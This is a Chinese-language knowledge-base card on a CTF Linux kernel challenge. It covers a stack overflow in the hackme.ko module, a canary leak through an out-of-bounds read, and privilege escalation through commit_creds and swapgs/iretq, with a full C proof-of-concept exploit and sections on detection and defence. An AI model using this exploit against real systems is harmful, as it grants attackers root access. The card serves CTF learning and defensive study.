---
id: binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop
title: kernel-rop：hackme 模块栈溢出 + hackme_read 越界读 canary + kernel ROP commit_creds 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-hackme-stack-overflow-canary-leak-commit-creds-rop
tags:
- kernel
- pwn
- stack-overflow
- canary-leak
- kernel-rop
- commit-creds
- ctf
- qemu
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V902
  verified_at: '2026-11-17T11:52:37+08:00'
  notes: 已对照原文全文核对（原文无图片）：hackme_write tmp[32]/0x80、长度检查仅拒绝 >0x1000、copy_from_user+memcpy 溢出；hackme_read 先 memcpy(tmp) 后检查长度、读 0xa0 字节在 0x80/8 取得 rbp-0x20 处 canary；payload 布局 canary+3 padding+目标地址与原文一致；commit_creds/prepare_kernel_cred 地址 ffffffff814c6410/ffffffff814c67f0 与原文 kallsyms 输出一致；swapgs+iretq 与 save_state 代码一致；已注明原文 movabs 逗号笔误。与既有内核题卡漏洞与泄露布局不同，非同链。未验证点：原文未给提权成功截图，PoC 未本机复现；/dev/hackme 设备名为按模块名推断。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop/
draft: false
kb_aliases:
- kernel-rop hackme
- hackme.ko
- hackme 内核模块 pwn
- kernel stack overflow canary leak
- commit_creds prepare_kernel_cred
- swapgs iretq userland return
---

## 一句话结论

kernel-rop 题目中 `hackme.ko` 的 write 把最多 0x1000 字节 memcpy 进 0x80 字节的栈缓冲区、read 又把栈缓冲区按用户长度拷回用户态；先用越界读拿到栈 canary，再用“canary + 3 个 padding + 目标地址”的布局覆盖返回地址，在关闭 KASLR/SMEP/SMAP/KPTI 的靶机环境里用 kernel ROP 执行 `commit_creds(prepare_kernel_cred(0))`，最后 `swapgs; iretq` 带保存的用户态寄存器返回 shell。

## 原理

- **保护开关（qemu 启动参数）**：canary 在内核编译时启用无法关闭；KASLR 用 `kaslr`/`nokaslr` 控制；SMEP 由 CR4 第 20 位控制，`-cpu ... +smep` 启用、`nosmep` 禁用；SMAP 由 CR4 第 21 位控制，`+smap` 启用、`nosmap` 禁用；KPTI 用 `kpti=1`/`nopti` 控制。本篇 Part 1 为便于入门关闭 KASLR（nokaslr），即所有保护关闭的实验室条件。
- **漏洞**：`hackme_write` 的栈帧里 `int tmp[32]` 仅 0x80 字节，长度检查只拒绝 `> 0x1000`，随后 `copy_from_user(hackme_buf, data, size)` 暂存到全局 `hackme_buf`，再 `memcpy(tmp, hackme_buf, size)` —— size 最大 0x1000 时可溢出 0x80 的 `tmp`。
- **泄露 canary**：`hackme_read` 先 `memcpy(hackme_buf, tmp, size)`（此时 tmp 是未初始化栈帧），长度检查在拷贝之后，再把 `hackme_buf` 拷给用户。读 0xa0 字节即可越过 `tmp` 读到 `rbp-0x20` 处的栈 canary；原文中 canary 位于读出数据的 `0x80/8` 下标。
- **覆盖返回地址的布局**：内核函数返回前有若干 `pop` 恢复寄存器，因此 canary 之后需要 3 个 8 字节 padding（原文代码为 3 个 0），之后才是被劫持的返回地址（具体填充数要按反汇编/gdb 确认）。canary 必须原样写回，否则触发 stack smashing 崩溃。
- **提权**：内核态执行 `commit_creds(prepare_kernel_cred(0))` 把当前进程 cred 换成 root；`prepare_kernel_cred`/`commit_creds` 地址可从 `/proc/kallsyms` 读取（需要 root）或在给定 vmlinux 中静态得到；KASLR 关闭时地址固定。
- **返回用户态**：内核 ROP 结束后不能直接 ret 回用户态代码（SMEP 开启会拦、特权级也不对），需 `swapgs` 切换 GS，再按 `SS|SP|RFLAGS|CS|RIP` 顺序在栈上构造 iret 帧并执行 `iretq`。为拿到正确的 CS/SS/RFLAGS/SP，exploit 在进入内核前用 `save_state()` 保存这些寄存器，提权后 iret 回 `get_root_shell`。
- **调试**：qemu 启动加 `-s` 开 gdb stub；从 `/proc/kallsyms` 拿到 `hackme_write`/`hackme_read` 地址后 `gdb ./vmlinux`、`target remote localhost:1234` 下断点即可单步。

## 触发条件

- 目标环境可加载并打开存在溢出/越界读的内核模块（hackme.ko），普通用户可对其 write/read。
- Part 1 条件：KASLR/SMEP/SMAP/KPTI 关闭（nokaslr/nosmep/nosmap/nopti），或用 `-append` 显式关闭；否则需要额外的泄露与绕过手段（Part 2 内容）。
- 能获取内核符号地址（/proc/kallsyms 可读或已知 vmlinux），或已知偏移可算基址。
- 具备保存/恢复用户态寄存器并执行提权后返回用户态的 exploit 代码。

## 利用步骤

1. 分析模块：确认 `hackme_write` 的 memcpy 长度可控且 `tmp` 只有 0x80；确认 `hackme_read` 有越界读。
2. 打开设备 `/dev/hackme`，read 0xa0 字节，取出 `0x80/8` 处的 canary（原文 `leak_info[0x80/8]`）。
3. 查 `commit_creds`、`prepare_kernel_cred` 地址（本例 `ffffffff814c6410`、`ffffffff814c67f0`，来自 /proc/kallsyms）。
4. 进入内核前调用 `save_state()` 保存 `user_cs/user_ss/user_sp/user_rflags`。
5. 构造 payload：`tmp` 0x80 字节占位 → canary → 3 个 8 字节 padding → 提权函数地址；write 触发溢出。
6. `escalate_privs` 在内核态执行 `prepare_kernel_cred(0)` → `commit_creds(rax)` → `swapgs` → push SS/SP/RFLAGS/CS/RIP 并 `iretq` 回到用户态 `get_root_shell`。
7. `get_root_shell` 中 `system("/bin/sh")`，确认 uid=0。
8. 需要观察栈帧时用 `qemu -s` + gdb 远程连接 `vmlinux`，对 hackme_write/read 下断点校准偏移。

## PoC

```c
unsigned long cookie, user_cs, user_ss, user_sp, user_rflags;

void save_state() {
    __asm__(".intel_syntax noprefix;"
            "mov user_cs, cs;"
            "mov user_ss, ss;"
            "mov user_sp, rsp;"
            "pushf;"
            "pop user_rflags;"
            ".att_syntax;");
}

void leak_cookie() {
    unsigned long leak_info[0xa0/8] = {0};
    read(global_fd, leak_info, 0xa0);
    cookie = leak_info[0x80/8];
}

void exploit() {
    unsigned long payload[0x100/8];
    unsigned long offset = 0x80/8;
    payload[offset++] = cookie;
    payload[offset++] = 0;   /* 3 个 padding，数目按实际反汇编校准 */
    payload[offset++] = 0;
    payload[offset++] = 0;
    payload[offset++] = (unsigned long)escalate_privs;
    write(global_fd, payload, sizeof(payload));
}

void escalate_privs() {
    user_rip = (unsigned long)get_root_shell;
    __asm__(".intel_syntax noprefix;"
            "movabs rax, 0xffffffff814c67f0;"   /* prepare_kernel_cred */
            "xor rdi, rdi;"
            "call rax;"
            "mov rdi, rax;"
            "movabs rax, 0xffffffff814c6410;"   /* commit_creds */
            "call rax;"
            "swapgs;"
            "mov r15, user_ss;    push r15;"
            "mov r15, user_sp;    push r15;"
            "mov r15, user_rflags;push r15;"
            "mov r15, user_cs;    push r15;"
            "mov r15, user_rip;   push r15;"
            "iretq;"
            ".att_syntax;");
}
```

说明：符号地址来自原文靶机（KASLR 关闭、nokaslr），偏移随内核版本变化；原文代码中 `movabs, rax, ...` 的逗号为笔误，应为 `movabs rax, imm64`。原文未给出提权成功截图，链路为按代码分析整理。

## 变体与关联

- 关联 [[binary-pwn-kernel-core-stack-overflow-rop]]：另一个 CTF 内核栈溢出（core.ko 16 位截断），同样采用 canary 泄露 + commit_creds ROP + swapgs/iretq，可对照不同泄露与布局。
- 关联 [[binary-pwn-kernel-ioctl-maxbuffer-stack-read-leak-rop-commit-creds]]：ioctl 改长度上限造成栈溢出、read 越界泄露 canary 与内核指针的同类题型。
- 关联 [[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]：SMEP 开启时把 ret2usr 替换为 kernel ROP 的原因与链构造。
- 关联 [[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]：KPTI 开启时的返回路径改为 `swapgs_restore_regs_and_return_to_usermode` trampoline。
- 变体：KASLR 开启时先用越界读泄露的返回地址/内核指针计算基址；SMEP/SMAP 开启时纯 kernel ROP 或 args 迁移（不直接读写用户页）；KPTI 开启时走 trampoline。
- 边界：模块长度检查能被完全伪造、canary 无法泄露、无可用 ROP gadget 或无法返回用户态时，需要换泄露/栈迁移/提权原语。

## 检测与防御

- 检测（防守/CTF 环境）：模块 write/read 长度与缓冲区不匹配、`memcpy` 目标为栈数组且长度来自用户；内核日志 stack smashing/GPF；`/proc/kallsyms` 被普通用户读取；qemu 调试端口暴露。
- 防御：内核模块对所有用户输入做严格长度校验并用 `copy_from_user` 直接写目标缓冲；开启 KASLR/SMEP/SMAP/KPTI 与 `kptr_restrict`；限制非特权用户 load/访问自定义模块设备；生产内核不出租任意模块加载能力。
- 开发：用 `check_object_size`/`fortify` 只是审计辅助，不能替代正确的长度限制。
